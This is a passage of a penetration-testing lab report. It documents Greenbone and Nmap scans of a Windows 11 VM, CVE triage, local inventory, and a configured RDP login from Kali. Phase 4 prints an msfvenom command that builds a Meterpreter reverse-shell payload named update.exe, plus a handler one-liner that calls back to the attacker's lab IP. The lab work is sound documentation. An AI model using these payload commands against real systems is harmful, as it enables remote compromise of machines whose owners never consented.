Failed to open lock file '/var/lib/openvas/gvm-checking': Permission denied
gvmd: Error trying to get checking lock
```

A later startup attempt also showed:

```text
Failed to open lock file '/var/lib/openvas/gvm-migrating': Permission denied
gvmd: A migrate is in progress
```

Systemd eventually reported:

```text
gvmd.service: Start request repeated too quickly.
gvmd.service: Failed with result 'start-limit-hit'.
```

These messages explain why the manager initially failed to start. They
are setup/service permission and migration-lock errors, not Windows 11
vulnerabilities.

---

## 4. Greenbone scan preparation and execution

The following commands were run after the GVM socket access and
feed/configuration issues had been resolved.

### 4.1 Retrieve available port lists

```bash
gvm-cli --config ~/.config/gvm-tools.conf socket --xml "<get_port_lists/>"
```

The response listed three port lists. The selected list was **All IANA
assigned TCP**:

```text
33d0cd82-57c6-11e1-8ed1-406186ea4fc5
```

The other returned lists were:

- All IANA assigned TCP and UDP
- All TCP and Nmap top 100 UDP

### 4.2 Retrieve available scan configurations

```bash
gvm-cli --config ~/.config/gvm-tools.conf socket --xml "<get_configs/>"
```

The response contained 14 configurations. The selected configuration was
**Full and fast**:

```text
daba56c8-73ec-11df-a475-002264764cea
```

### 4.3 Retrieve available scanners

```bash
gvm-cli --config ~/.config/gvm-tools.conf socket --xml "<get_scanners/>"
```

The response listed two scanners:

- `CVE`
- `OpenVAS Default`

The selected scanner was **OpenVAS Default**:

```text
08b69003-5fc2-4037-a479-93b440211c73
```

### 4.4 Create the Windows 11 target

The target was registered with the actual Windows 11 IP address and the
selected TCP port list:

```bash
gvm-cli --config ~/.config/gvm-tools.conf socket --xml \
"<create_target><name>Windows 11 Pro</name><hosts>192.168.56.104</hosts><port_list id='33d0cd82-57c6-11e1-8ed1-406186ea4fc5'/></create_target>"
```

Greenbone returned:

```text
status="201"
status_text="OK, resource created"
```

Target ID:

```text
89f45d1c-3609-4c40-99c2-871925df505f
```

### 4.5 Create the Full and Fast scan task

```bash
gvm-cli --config ~/.config/gvm-tools.conf socket --xml \
"<create_task><name>Windows 11 Pro - Phase 03 Full and Fast</name><config id='daba56c8-73ec-11df-a475-002264764cea'/><target id='89f45d1c-3609-4c40-99c2-871925df505f'/><scanner id='08b69003-5fc2-4037-a479-93b440211c73'/></create_task>"
```

Greenbone returned:

```text
status="201"
status_text="OK, resource created"
```

Task ID:

```text
565e29d4-f201-4e54-8b32-7603f2ee17e5
```

### 4.6 Start the scan

```bash
gvm-cli --config ~/.config/gvm-tools.conf socket --xml \
"<start_task task_id='565e29d4-f201-4e54-8b32-7603f2ee17e5'/>"
```

Greenbone returned:

```text
status="202"
status_text="OK, request submitted"
```

Report ID:

```text
50c60338-b96f-46f7-b0b4-832685c6f154
```

### 4.7 Check scan progress

The task was checked while it was running:

```bash
gvm-cli --config ~/.config/gvm-tools.conf socket --xml \
"<get_tasks task_id='565e29d4-f201-4e54-8b32-7603f2ee17e5'/>"
```

The first status response showed:

```text
<status>Running</status>
<progress>0</progress>
```

The same command was run again later. The final supplied screenshot
showed:

```text
<status>Done</status>
<progress>100</progress>
<report_count>1<finished>1</finished></report_count>
```

The task was named:

```text
Windows 11 Pro - Phase 03 Full and Fast
```

The final task summary showed one informational result and one warning,
with zero Critical, High, Medium, and Low results.

**Important:** Creating a target and task only prepares the scan.
`start_task` launches it, and `get_tasks` checks whether it has
finished. These commands had different purposes; they were not duplicate
scans.

---

## 5. Nmap vulnerability checks

The target IP used in the saved Nmap output was `192.168.56.104`.

### 5.1 General vulnerability-script scan

```bash
sudo nmap -n -Pn --script vuln -p 445,3389,5985 -oN vuln_scan-01.txt 192.168.56.104
```

Recorded result:

Port Service State

---

445/tcp Microsoft-DS Filtered
3389/tcp MS-WBT-Server / RDP Filtered
5985/tcp WinRM Filtered

Output file:

```text
vuln_scan-01.txt
```

### 5.2 Specific MS17-010 check

```bash
sudo nmap -n -Pn -p445 --script smb-vuln-ms17-010 -oN ms17-010_check-02.txt 192.168.56.104
```

Recorded result:

```text
445/tcp filtered microsoft-ds
```

Output file:

```text
ms17-010_check-02.txt
```

**Interpretation:** Because TCP/445 was filtered, the MS17-010 script
could not establish whether SMB was vulnerable. This is an inconclusive
remote check, not a confirmed patched result and not a confirmed
vulnerability.

---

## 6. Windows Defender Firewall evidence

The supplied Windows PowerShell screenshots contain the following
commands and results.

### 6.1 Check firewall profile state

```powershell
Get-NetFirewallProfile | Select-Object Name, Enabled
```

Recorded output:

Firewall profile Enabled

---

Domain True
Private True
Public True

### 6.2 List enabled inbound allow rules

```powershell
Get-NetFirewallRule -Direction Inbound -Enabled True -Action Allow | Format-Table DisplayName, Profile
```

The output listed multiple enabled inbound allow rules, including
Windows networking, Network Discovery, Remote Assistance, Wi-Fi Direct,
media streaming, and application-related rules.

The supplied screenshots show the rule listing across multiple terminal
views. They do not provide a complete exported rule file, so this report
does not claim that every listed rule was individually tested from Kali.

### 6.3 Patch inventory limitation

The original Phase 03 plan also listed:

```powershell
wmic qfe list full
```

No output for this command appears in the supplied evidence. Therefore,
this report does not claim to have verified the installed Windows
hotfix/patch inventory.

---

## 7. Command checklist and completion status

---

Command / operation Purpose Status

---

`gvmd --create-user=admin` Create Greenbone Done
administrator

`gvmd --get-users --verbose` Verify administrator Done
and UUID

`gvmd --user=admin --new-password=...` Set administrator Attempted; weak test
password credential must be
rotated

`greenbone-feed-sync --type gvmd-data` Synchronize manager Done
data feed

`gvmd --rebuild-gvmd-data=all` Rebuild manager Initially blocked;
data/configuration later recovery sequence
objects completed

`gvm-cli ... <get_port_lists/>` Retrieve port lists Done

`gvm-cli ... <get_configs/>` Retrieve scan Done
configurations

`gvm-cli ... <get_scanners/>` Identify scanner Done

`gvm-cli ... <create_target>` Register Windows 11 Done
target

`gvm-cli ... <create_task>` Prepare scan task Done

`gvm-cli ... <start_task>` Start scan Done

`gvm-cli ... <get_tasks>` Check task Done
progress/results  
 summary

Nmap `--script vuln` Test selected Windows Done; ports filtered
service ports

Nmap `smb-vuln-ms17-010` Check legacy SMB Done; port filtered
vulnerability

`Get-NetFirewallProfile` Verify firewall Done; all enabled
profiles

`Get-NetFirewallRule` List enabled inbound Done
allow rules

`wmic qfe list full` Retrieve installed Not evidenced / not
hotfixes included in results

---

---

## 8. Difficulties encountered and resolutions

---

Difficulty Observed error / behavior Resolution or final
state

---

GVM daemon could not Permission denied for Service/data ownership
create semaphore `/var/lib/gvm/gvmd.sem` and startup
troubleshooting
performed

GVM checking lock Permission denied for Investigated manager
unavailable `/var/lib/openvas/gvm-checking` startup and lock state

Migration lock error `A migrate is in progress` Stopped manager,
checked process,
attempted rebuild, then
started manager

Systemd restart limit `start-limit-hit` Recovered service
reached startup sequence

GVM admin password `read: -p: no coprocess` Used shell-compatible
input hidden-input syntax

Empty password variable `New password rejected: Empty password` Re-entered credentials
and corrected password
handling

GVM Tools socket access `Errno 13 Permission denied` Added Kali user to
`_gvm` group and
refreshed group
membership

Attempt to run GVM `This tool MUST NOT be run as root user` Ran `gvm-cli` as normal
Tools with sudo Kali user after group
fix

Feed metadata rebuild `Feed owner not set or invalid` Synchronized feed and
attempted feed-owner
setting update

Feed lock `Failed to rebuild gvmd data: Feed locked` Stopped `gvmd`, checked
for running process,
retried rebuild,
restarted services

Deprecated `Auth` section will be ignored in future Current commands still
configuration warning returned successful GMP
responses; future
config migration may be
needed

---

### Important lessons

1.  `gvm-cli` must be run as the normal Kali user, not with `sudo`.
2.  The Kali user needs access to the `_gvm` socket group.
3.  A running service does not automatically mean that feeds, scan
    configurations, and scanner access are ready.
4.  A target is not scanned merely because it has been created. The task
    must be created and started.
5.  `get_tasks` was used first to see the running state and later to
    confirm completion.
6.  A filtered port is not proof that the service is patched; it means
    the remote scan could not establish the port's state.

---

## 9. Final findings and risk interpretation

---

Finding / observation Evidence Assessment

---

Windows Defender Domain, Private, Public Confirmed security
Firewall enabled all `True` control

SMB TCP/445 filtered Nmap general scan and Remote SMB
MS17-010 check vulnerability status
inconclusive

RDP TCP/3389 filtered Nmap general Not reachable in this
vulnerability scan scan

WinRM TCP/5985 filtered Nmap general Not reachable in this
vulnerability scan scan

Greenbone informational Final task summary: 1 Result name and details
result must be reviewed

Greenbone warning Final task summary: 1 Result name and details
result must be reviewed

Critical / High / Final task summary: 0 None recorded in the
Medium / Low Greenbone in each category supplied summary
results

Confirmed CVE No CVE details visible No CVE can be confirmed
in supplied evidence from current evidence

---

### Priority conclusion

The most defensible conclusion from the evidence is that the Windows
Defender Firewall was enabled and the tested SMB, RDP, and WinRM ports
were filtered from the Kali host. The available Greenbone summary did
not report Critical, High, Medium, or Low findings.

This does not establish that the target is completely secure. The two
Greenbone result entries must be opened in the detailed report, and a
credentialed assessment or local patch inventory would be needed for
stronger coverage.

---

## 10. Limitations and follow-up evidence

The following items should be kept explicit in the final project report:

- The Greenbone scan was run without Windows credentials configured in
  the target.
- The detailed names, OIDs, descriptions, and solution text for the
  one informational result and one warning were not captured in the
  supplied task-summary screenshot.
- Nmap could not test the vulnerability scripts against the filtered
  SMB, RDP, and WinRM ports.
- The Windows hotfix inventory (`wmic qfe list full`) is not present
  in the evidence supplied for this phase.
- The firewall allow-rule list was captured, but the supplied
  screenshots do not prove that each rule is remotely reachable.
- The report-level `severity=99.0` field was recorded but not
  interpreted as a CVSS score.

**Recommended final evidence to add:** Open the completed Greenbone
report in the web interface, capture the Results table and the details
of both results, and export the report (PDF or XML). This will allow the
final vulnerability list to name the exact findings instead of guessing.

---

## 11. Evidence files and screenshots

The following evidence was supplied for this phase:

---

Evidence Description

---

`gvmd_error-06(1).txt` Initial GVM daemon permission and
lock errors

`gvmd_error_after_fix-07(1).txt` Repeated startup/migration-lock
errors during troubleshooting

`vuln_scan-01.txt` Nmap vulnerability-script scan

`ms17-010_check-02.txt` SMB MS17-010 check

`gvm-target-created-08.png` Port-list query and successful
target creation

`RETRIVE-SCAN-CONFIG-09.png` Greenbone scan configuration
retrieval

`retrive-scanner-10.png` Greenbone scanner retrieval

`create-scan-task-11(1).png` Successful task creation

`start-scan-12.png` Scan start and initial running
status

`check-scan-progress-13.png` Final task status and result counts

`details-03(1).png` Windows Firewall profile and
inbound allow-rule output

`windows11-details-04(1).png` Additional inbound allow-rule
output

`windows11-details-05(1).png` Continuation of inbound allow-rule
output

---

---

## 12. Phase 03 completion statement

**Phase 03 --- Vulnerability Analysis: scan execution completed.**

The Windows 11 Pro target (`192.168.56.104`) was registered in
Greenbone, the Full and fast task was created and executed, and the
final task status reached **Done / 100%**. Nmap vulnerability checks
were also completed. The firewall profiles were confirmed enabled, and
the tested Windows service ports were filtered.

The supplied evidence contains no confirmed CVE. The two Greenbone
results (one informational and one warning) require detailed report
inspection before their names and technical meaning can be stated.

**Phase 03 deliverables:** command history, setup troubleshooting
record, scan configuration, target/task identifiers, Nmap output,
firewall evidence, scan completion evidence, findings summary, and
limitations.

**End of Phase 03.**

# Phase 4 --- Controlled Remote-Access Validation Report

## Windows 11 Pro Target \| Kali Linux Attacker \| VirtualBox Lab

**Report date:** 1 December 2026\
**Assessment phase:** Phase 4 --- Exploitation Feasibility /
Remote-Access Validation\
**Target:** Windows 11 Pro 26H2\
**Target IP:** `192.168.56.104`\
**Attacker:** Kali Linux\
**Attacker IP during the successful Metasploit handler test:**
`192.168.56.102`\
**Target network:** VirtualBox Host-Only lab network\
**Primary objective:** Determine whether an authenticated remote-access
path could be established from Kali to the Windows 11 VM while retaining
Windows Defender and Windows Firewall protection.

---

## 1. Executive summary

The assessment initially found no confirmed open TCP ports in the
full-port scan and no confirmed open UDP ports in the selected UDP
checks. SMB (TCP 445) was filtered, and remote OS fingerprinting could
not identify the Windows build because the target's TCP ports did not
return sufficient responses.

An earlier Meterpreter reverse-TCP experiment was unsuccessful as a
persistent session. Windows Security Protection History recorded
Meterpreter-related detections and removal/quarantine of `update.exe`.

The assessment then identified that Remote Desktop Services (RDP) and
WinRM were stopped. For a separate, controlled remote-access validation,
RDP was enabled on the Windows 11 VM, the `TermService` service was
started, and the built-in **Remote Desktop** Windows Firewall rule group
was enabled. The Windows Firewall itself was not globally disabled.

Kali subsequently confirmed TCP port 3389 was open. Using the local
Windows account `labadmin`, FreeRDP authenticated successfully and
displayed the Windows 11 desktop inside the Kali environment.

**Final outcome: Authenticated RDP remote access was successfully
established.**

This result demonstrates a legitimate, configured remote-administration
path. It does **not** demonstrate a successful vulnerability exploit, a
Meterpreter session, a Defender bypass, or privilege escalation.

---

## 2. Scope, environment and constraints

Item Value

---

Attacker OS Kali Linux
Target OS Windows 11 Pro
Target release 26H2
Target build `26300.9457` (registry build number `26300`)
Target IP `192.168.56.104`
Target hostname `DESKTOP-80901TU`
Local account used for RDP `labadmin`
Workgroup/domain status `WORKGROUP` (standalone workstation)
Virtualization Oracle VirtualBox
Target MAC shown by Nmap `08:00:27:FD:24:A5`
Windows Firewall Not globally disabled
Microsoft Defender Not disabled for the final RDP validation
Final remote-access service RDP / TCP 3389

### Security-control clarification

The following statements are deliberately distinguished:

1.  **Windows Firewall was not turned off globally** for the final RDP
    test.
2.  The built-in **Remote Desktop** firewall rule group was explicitly
    enabled. This changes the firewall's rule configuration and permits
    the intended RDP traffic; it is not the same as disabling the
    firewall.
3.  The `TermService` service was configured to start and was started.
4.  Microsoft Defender was not disabled as a prerequisite for the
    successful RDP login.
5.  During the earlier, separate Meterpreter payload experiment,
    Protection History showed `Behavior:Win32/Meterpreter.gen!A` and
    `Behavior:Win32/Meterpreter.gen!D` detections and
    removal/quarantine. A previous Protection History screenshot also
    stated that real-time protection was off at that time. Therefore,
    this report does **not** claim that Defender's real-time protection
    remained enabled throughout every earlier experiment.
6.  The successful RDP result was achieved through a deliberately
    enabled legitimate remote-access service and its specific firewall
    rule, not by bypassing Windows security.

---

## 3. Phase 4 activity timeline

### 3.1 Initial route and attacker IP identification

The route lookup was used to identify the Kali source address used to
reach the target:

```bash
ip route get 192.168.56.104
```

Observed output:

```text
192.168.56.104 dev eth0 src 192.168.56.102 uid 1000
```

**Finding:** Kali used `192.168.56.102` as its source address on `eth0`.

### 3.2 Earlier Meterpreter payload and handler experiment

The following payload-generation command was proposed/used in the
earlier experiment:

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.56.102 LPORT=4444 -f exe -o update.exe
```

**Address note:** The corrected payload/handler configuration used
Kali's lab IP `192.168.56.102`, consistent with the route lookup and
handler output.

The handler command shown in the Kali terminal was:

```bash
msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST 192.168.56.102; set LPORT 4444; run"
```

The handler output showed:

```text
Started reverse TCP handler on 192.168.56.102:4444
Sending stage (...) to 192.168.56.104
Meterpreter session 1 opened (...)
192.168.56.104 - Meterpreter session 1 closed. Reason: Died
```

**Finding:** A Meterpreter session briefly opened and then died. This
was not a stable or completed post-exploitation session.

### 3.3 Windows Defender Protection History

Windows Security Protection History showed:

- `Behavior:Win32/Meterpreter.gen!D`
- `Behavior:Win32/Meterpreter.gen!A`
- Statuses including **Removed** and **Quarantined**
- Affected item: `C:\Users\LabAdmin\Pictures\update.exe`
- Defender's description stated that the program was dangerous and
  executed commands from an attacker.

**Finding:** Defender detected and removed/quarantined the
Meterpreter-related executable. This is evidence of endpoint behavioral
detection in the earlier payload experiment.

### 3.4 Metasploit SMB module exploration

The SMB version scanner was selected:

```text
use auxiliary/scanner/smb/smb_version
```

Its options were inspected:

```text
show options
```

The target was assigned:

```text
set RHOSTS 192.168.56.104
```

The module's required target parameter is `RHOSTS`. `RPORT` was optional
in the displayed options; the default SMB port is 445, so no change was
necessary for that module.

Other SMB, RDP, WinRM and HTTP modules were considered in the assessment
plan. The following were the module names documented for
discovery/assessment:

```text
auxiliary/scanner/smb/smb_version
auxiliary/scanner/smb/smb2
auxiliary/scanner/smb/smb_enumshares
auxiliary/scanner/smb/smb_enumusers
auxiliary/scanner/smb/smb_ms17_010
auxiliary/scanner/rdp/rdp_scanner
auxiliary/scanner/winrm/winrm_auth_methods
auxiliary/scanner/http/http_version
auxiliary/scanner/http/title
auxiliary/scanner/portscan/tcp
```

These names are recorded as modules considered in the plan; this report
does not claim that every listed module was run successfully.

---

## 4. TCP attack-surface assessment

### 4.1 Initial full TCP scan

Command:

```bash
sudo nmap -sS -Pn -p- -T4 --open -oN phase4-open-ports.txt 192.168.56.104
```

**Observed issue:** Nmap aborted with an internal MassDNS assertion:

```text
nmap: massdns.cc:763: bool DNS::ResolverImpl::resolve_nsock():
Assertion `new_reqs.empty()' failed.
zsh: abort
```

This was an Nmap crash, not a target vulnerability result.

### 4.2 Retry with DNS resolution disabled

Command:

```bash
sudo nmap -n -sS -Pn -p- -T4 --open -oN phase4-open-ports.txt 192.168.56.104
```

Observed completion:

```text
Nmap done: 1 IP address (1 host up) scanned in 1418.05 seconds
```

No open ports were displayed with `--open`.

**Finding:** No confirmed open TCP ports were reported by this full-port
scan at that time. The target was still detected as up.

### 4.3 SMB OS discovery attempt

First command:

```bash
sudo nmap -Pn -p 445 --script smb-os-discovery 192.168.56.104 -oN win11-os-verification-29.txt
```

It hit the same MassDNS assertion and aborted.

Retry with DNS resolution disabled:

```bash
sudo nmap -n -Pn -p 445 --script smb-os-discovery 192.168.56.104 -oN win11-os-verification-30.txt
```

Observed result:

```text
PORT    STATE    SERVICE
445/tcp filtered microsoft-ds
```

**Finding:** TCP 445 was filtered. SMB OS discovery could not retrieve
the target's OS information.

### 4.4 OS fingerprint attempt

Command:

```bash
sudo nmap -n -Pn -O --osscan-limit 192.168.56.104 -oN win11-os-fingerprint-31.txt
```

Observed result:

```text
All 1000 scanned ports on 192.168.56.104 are in ignored states.
Not shown: 1000 filtered tcp ports (no-response)
```

**Finding:** Nmap could not obtain a useful remote OS fingerprint
because the scanned TCP ports were filtered and returned no responses.

---

## 5. UDP attack-surface assessment

UDP scans were performed to investigate common services not covered by
the TCP scan. An `open|filtered` result with `no-response` is
**inconclusive**: it does not confirm an open service.

### 5.1 Top 100 UDP ports

```bash
sudo nmap -n -sU -Pn --top-ports 100 -T3 --reason -oN phase4-udp-top100-16.txt 192.168.56.104
```

Observed:

```text
All 100 scanned ports ... are in ignored states.
Not shown: 100 open|filtered udp ports (no-response)
```

### 5.2 DNS --- UDP 53

```bash
sudo nmap -n -sU -Pn -sV -p 53 --reason 192.168.56.104 -oN phase4-udp-dns-17.txt
```

Result:

```text
53/udp open|filtered domain no-response
```

### 5.3 SNMP --- UDP 161

```bash
sudo nmap -n -sU -Pn -sV -p 161 --reason 192.168.56.104 -oN phase4-udp-snmp-18.txt
```

Result:

```text
161/udp open|filtered snmp no-response
```

The same SNMP check was repeated and saved as:

```bash
sudo nmap -n -sU -Pn -sV -p 161 --reason 192.168.56.104 -oN phase4-udp-snmp-19.txt
```

Result was again `open|filtered` with `no-response`.

### 5.4 NTP --- UDP 123

```bash
sudo nmap -n -sU -Pn -sV -p 123 --reason 192.168.56.104 -oN phase4-udp-ntp-20.txt
```

Result:

```text
123/udp open|filtered ntp no-response
```

### 5.5 Additional UDP ports

```bash
sudo nmap -n -sU -Pn -sV -p 67,68,69,1900,5353 --reason 192.168.56.104 -oN phase4-udp-additional-21.txt
```

The command was repeated with a second output filename:

```bash
sudo nmap -n -sU -Pn -sV -p 67,68,69,1900,5353 --reason 192.168.56.104 -oN phase4-udp-additional-22.txt
```

Observed states:

```text
67/udp   open|filtered dhcps    no-response
68/udp   open|filtered dhcpc    no-response
69/udp   open|filtered tftp     no-response
1900/udp open|filtered upnp     no-response
5353/udp open|filtered zeroconf no-response
```

### 5.6 SSDP / UPnP discovery --- UDP 1900

```bash
sudo nmap -n -sU -Pn -p 1900 --script upnp-info --reason 192.168.56.104 -oN phase4-ssdp-discovery-25.txt
```

Result:

```text
1900/udp open|filtered upnp no-response
```

No UPnP device information was returned.

### 5.7 mDNS broadcast discovery attempt

```bash
sudo nmap -n --script broadcast-dns-service-discovery -e eth0 -oN phase4-mdns-discovery-26.txt
```

Nmap reported:

```text
WARNING: No targets were specified, so 0 hosts scanned.
```

**Finding:** This command did not scan the target because no target was
specified. It is recorded as an unsuccessful discovery attempt, not as
evidence that mDNS was disabled.

### 5.8 Targeted mDNS service-discovery attempt

```bash
sudo nmap -n -Pn -sU -p 5353 --script dns-service-discovery 192.168.56.104 -oN phase4-mdns-targeted.txt
```

The command was issued as a targeted mDNS/DNS service-discovery check.
No successful service advertisement or useful discovery result was
recorded in the assessment notes.

### 5.9 Final selected UDP verification

```bash
sudo nmap -n -sU -Pn -p 53,123,161,5353 --reason 192.168.56.104 -oN phase4-udp-final-verification.txt
```

Observed:

```text
53/udp   open|filtered domain   no-response
123/udp  open|filtered ntp      no-response
161/udp  open|filtered snmp     no-response
5353/udp open|filtered zeroconf no-response
```

**UDP conclusion:** No UDP port was confirmed open by these probes. The
`open|filtered` results are inconclusive and must not be reported as
confirmed open services.

---

## 6. Vulnerability research and CVE triage

### 6.1 SearchSploit research

The following SearchSploit searches were used:

```bash
searchsploit microsoft windows | tee searchsploit-microsoft-windows-28.txt
```

```bash
searchsploit -t "Windows 11" | tee searchsploit-win11-only-29.txt
```

A candidate entry was inspected:

```bash
searchsploit -x 52330
```

The source was opened in Gedit using the path lookup workflow:

```bash
searchsploit -p 52330
```

The candidate was described as a Windows SMB Client
privilege-escalation/RCE chain associated with CVE-2025-33073. Its own
description listed prerequisites including domain authentication and
specific SMB/NTLM relay conditions. The standalone lab was a `WORKGROUP`
machine, and those prerequisites were not established. It was not
treated as a confirmed vulnerability.

### 6.2 CVE-2025-24054 research

The following command was used to inspect the SearchSploit entry:

```bash
searchsploit -x 52478
```

The source file was opened for review with:

```bash
gedit /usr/share/exploitdb/exploits/windows/remote/52478.py
```

The following path lookup is a fallback/suggested command; its execution
is not confirmed by the available record:

```bash
searchsploit -p 52478
```

The reviewed Python PoC generated a `.library-ms` XML file inside a ZIP,
with a UNC network-share reference. It did not create a Meterpreter
session. The target's Windows build was later identified as 26H2, build
26300.9457. The CVE's published affected-version list reviewed during
the assessment did not establish that this target was affected.

**Finding:** CVE-2025-24054 was not validated on this target and was not
used to gain access.

---

## 7. Windows 11 local configuration evidence

At this point, the assessment temporarily used read-only commands
directly on the Windows 11 VM to identify its version and configuration.
These commands did not disable Defender or the Windows Firewall.

### 7.1 Windows version

Command:

```cmd
winver
```

Observed:

```text
Windows 11 Pro
Version 26H2
OS Build 26300.9457
```

### 7.2 Detailed system information

```cmd
systeminfo
```

Relevant observed details:

- OS Name: Microsoft Windows 11 Pro
- OS Version: `10.0.26300 N/A Build 26300`
- System Type: x64-based PC
- System Model: VirtualBox
- Domain: `WORKGROUP`
- Host Name: `DESKTOP-80901TU`
- Target IPv4 address: `192.168.56.104`
- Five hotfixes were listed in the displayed output.

### 7.3 Build number

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v CurrentBuildNumber
```

Observed:

```text
CurrentBuildNumber    REG_SZ    26300
```

### 7.4 Display version

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v DisplayVersion
```

Observed:

```text
DisplayVersion    REG_SZ    26H2
```

### 7.5 Domain/workgroup identification

```cmd
systeminfo | findstr /B /C:"Domain"
```

Observed:

```text
Domain: WORKGROUP
```

### 7.6 User identity

```cmd
whoami
```

Observed:

```text
desktop-80901tu\labadmin
```

This identified the local account as `labadmin` on `DESKTOP-80901TU`.

### 7.7 Installed Windows hotfixes

The `systeminfo` output showed these five hotfix IDs:

The following WMIC query is included as a **suggested follow-up command
only**; the available evidence does not confirm that it was executed:

```cmd
wmic qfe get HotFixID,InstalledOn,Description
```

```text
KB5126052
KB5121794
KB5135000
KB5129195
KB5124007
```

### 7.8 Installed desktop applications

In PowerShell (Administrator), the registry uninstall entries were
queried:

```powershell
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*,HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\* |
Where-Object {$_.DisplayName} |
Select-Object DisplayName,DisplayVersion,Publisher |
Sort-Object DisplayName |
Format-Table -AutoSize
```

The results were exported to CSV:

```powershell
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*,HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\* |
Where-Object {$_.DisplayName} |
Select-Object DisplayName,DisplayVersion,Publisher |
Sort-Object DisplayName |
Export-Csv "$env:USERPROFILE\Desktop\installed-apps.csv" -NoTypeInformation
```

The visible application inventory included:

Application Version shown

---

Microsoft Edge `152.0.4191.66`
Microsoft Edge WebView2 Runtime `152.0.4191.66`
Oracle VirtualBox Guest Additions `7.2.16.174877`

### 7.9 Microsoft Store / AppX package inventory

```powershell
Get-AppxPackage -AllUsers | Select-Object Name,Version,Publisher | Format-Table -AutoSize
```

The output listed Windows and Microsoft packages, including Microsoft
Edge Stable and Windows built-in applications. This was an inventory
command; it did not exploit or modify the packages.

---

## 8. Remote-access service investigation

### 8.1 Initial service status

On Windows 11 PowerShell (Administrator):

```powershell
Get-Service TermService,WinRM,sshd -ErrorAction SilentlyContinue |
Select-Object Name,Status,StartType
```

Observed:

```text
Name         Status    StartType
TermService  Stopped   Manual
WinRM        Stopped   Manual
```

`sshd` did not appear in the returned list.

**Finding:** RDP and WinRM were stopped at the time of the initial
service check. OpenSSH Server was not found by this service query.

### 8.2 Controlled RDP configuration

For a separate, authorized remote-access validation, the following
commands were run on Windows 11 PowerShell (Administrator).

Enable Remote Desktop in the Windows Terminal Server configuration:

```powershell
Set-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Terminal Server" -Name fDenyTSConnections -Value 0
```

Set the Remote Desktop service startup type:

```powershell
Set-Service -Name TermService -StartupType Manual
```

Start Remote Desktop Services:

```powershell
Start-Service TermService
```

Enable the built-in Remote Desktop firewall rule group:

```powershell
Enable-NetFirewallRule -DisplayGroup "Remote Desktop"
```

Verify that the RDP listener is active:

```powershell
Get-NetTCPConnection -LocalPort 3389 -State Listen
```

**Security interpretation:** The Windows Firewall remained enabled. Only
the specific Remote Desktop firewall rule group was enabled to permit
the intended RDP connection. This was a controlled configuration change,
not a firewall bypass.

---

## 9. Kali verification of RDP

After the Windows-side RDP configuration, the following command was run
on Kali:

```bash
sudo nmap -n -Pn -p 3389 -sV 192.168.56.104
```

Observed result:

```text
PORT     STATE SERVICE       VERSION
3389/tcp open  ms-wbt-server
```

Nmap reported that the service fingerprint was unrecognized, but the
port state was clearly `open`.

**Finding:** TCP 3389 was reachable from Kali and the target was
accepting RDP connections.

---

## 10. Successful authenticated RDP connection

### 10.1 Initial FreeRDP connection attempt

The first command was:

```bash
xfreerdp /v:192.168.56.104 /u:labadmin /cert:ignore
```

FreeRDP displayed keyboard mapping and certificate warnings and prompted
for a domain.

The certificate warning was expected because `/cert:ignore` tells
FreeRDP to bypass server certificate validation. This is acceptable only
for the isolated lab test; it is not recommended for production
connections.

### 10.2 Local-account format

The Windows account identified by `whoami` was:

```text
DESKTOP-80901TU\labadmin
```

The local-account form used for the subsequent connection attempt was:

```bash
xfreerdp /v:192.168.56.104 /u:'.\labadmin' /cert:ignore
```

The Windows account password was supplied at the authentication prompt.
The Windows Hello PIN is not interchangeable with the account password.

### 10.3 Evidence of successful authentication

The final Kali screenshot showed the Windows 11 desktop in a FreeRDP
window. The terminal log included:

```text
Logon Info V2 [DESKTOP-80901TU\LabAdmin [1]]
Logon Extended Info
[cookie: TRUE, LogonId: 1, errorInfo: FALSE, ...]
```

**Finding:** The RDP client authenticated successfully and displayed the
Windows desktop.

The recorded local-account command associated with the successful
session was:

```bash
xfreerdp /v:192.168.56.104 /u:'.\labadmin' /cert:ignore
```

The earlier attempt was also recorded:

```bash
xfreerdp /v:192.168.56.104 /u:labadmin /cert:ignore
```

The final screenshot shows the Windows desktop and FreeRDP logon
information. The transcript does not independently expose every
keystroke at the final prompt, so the desktop and `errorInfo: FALSE` log
are the primary proof of successful authentication.

---

## 11. Final results

---

Test Result Interpretation

---

Full TCP scan No open ports reported No confirmed TCP
at initial scan exposure in that scan

Selected UDP scans `open|filtered`, no No confirmed open UDP
response service

SMB TCP 445 Filtered SMB not remotely
enumerable

Remote OS fingerprint Unsuccessful Insufficient response
from filtered ports

Meterpreter payload Session opened then No persistent
experiment died; payload Meterpreter access
detected/removed

Windows version 26H2, build 26300.9457 Target OS identified
identification locally

Initial RDP service Stopped RDP was not initially
status running

Initial WinRM status Stopped WinRM was not initially
running

RDP after controlled TCP 3389 open RDP listener reachable
configuration

FreeRDP authentication Successful Authenticated remote
desktop access achieved

---

---

## 12. What was and was not achieved

### Achieved

- Identified the target and Kali network addresses.
- Completed a full TCP scan attempt and documented the Nmap resolver
  crash and retry.
- Assessed selected UDP services.
- Documented SMB filtering and the limitations of remote OS
  fingerprinting.
- Recorded Defender's earlier Meterpreter detection and
  removal/quarantine.
- Identified the Windows 11 Pro release, build, hostname, workgroup
  and local account.
- Inventoried installed applications and AppX packages.
- Identified that RDP and WinRM were initially stopped.
- Enabled RDP for a controlled lab validation.
- Kept Windows Firewall globally enabled and enabled only the specific
  Remote Desktop firewall rule group.
- Confirmed TCP 3389 was open from Kali.
- Successfully authenticated to the Windows 11 desktop using the local
  `labadmin` account.

### Not achieved / not demonstrated

- No persistent Meterpreter session was established.
- No Windows vulnerability was successfully exploited to obtain the
  RDP session.
- No Defender bypass was demonstrated.
- No privilege escalation was demonstrated.
- No successful SMB access was demonstrated.
- No UDP service was confirmed open by the recorded UDP probes.
- No claim is made that all Windows 11 vulnerabilities have been ruled
  out.

---

## 13. Security recommendations and cleanup

The RDP configuration was deliberately changed for the lab test. If RDP
is not needed after evidence collection, restore the original state.

On Windows 11 PowerShell (Administrator):

```powershell
Disable-NetFirewallRule -DisplayGroup "Remote Desktop"
```

